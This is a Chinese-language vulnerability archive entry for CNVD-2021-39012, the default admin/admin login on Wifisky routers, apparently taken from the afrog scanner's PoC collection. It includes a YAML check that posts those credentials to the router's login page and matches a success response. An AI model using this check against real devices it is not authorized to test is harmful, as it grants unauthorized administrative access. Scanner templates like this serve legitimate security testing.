---
title: 'CNVD-2021-39012: Wifisky Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Wifisky
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-39012.yaml
biupoc_url: https://poc.biu.life/ti/-xCUcLhCb9sUoQzlMos6zWv-z1FRfHd-tG-M7CVXr9no8oylIZUlecqxvkFu4tgXW9bHmCHrZ9eZhGrQ16AOFBs
references:
- https://avd.aliyun.com/detail?id=AVD-2021-894389
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-39012
- https://zone.ci/e/tags/?tagname=CNVD-2021-39012
- https://s4e.io/tools/wifisky-default-password-scanner
- https://www.ddosi.org/f-vuln/
- https://github.com/GANGE666/Vulnerabilities
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
---

# CNVD-2021-39012: Wifisky Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-xCUcLhCb9sUoQzlMos6zWv-z1FRfHd-tG-M7CVXr9no8oylIZUlecqxvkFu4tgXW9bHmCHrZ9eZhGrQ16AOFBs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wifisky
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="WIFISKY-7层流控路由器"

## PoC

```yaml
id: CNVD-2021-39012

info:
  name: Wifisky Default Password
  author: Print1n
  severity: high
  verified: false
  description: |-
    app="WIFISKY-7层流控路由器"
  reference:
    - https://securityforeveryone.com/tools/wifisky-default-password-scanner
  tags: cnvd,cnvd2021,default-login
  created: 2021/10/23

rules:
  r0:
    request:
      method: POST
      path: /login.php?action=login&type=admin
      body: username=admin&password=admin
    expression: response.status == 200 && response.headers["content-type"].contains("text/html") && response.body.bcontains(b'"success":"true"') && response.body.bcontains(b'"data":')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-39012-wifisky-default-password.yaml`](../../pocs/2025/2025_cnvd-2021-39012-wifisky-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-39012.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-894389
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-39012
- https://zone.ci/e/tags/?tagname=CNVD-2021-39012
- https://s4e.io/tools/wifisky-default-password-scanner
- https://www.ddosi.org/f-vuln/
- https://github.com/GANGE666/Vulnerabilities
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
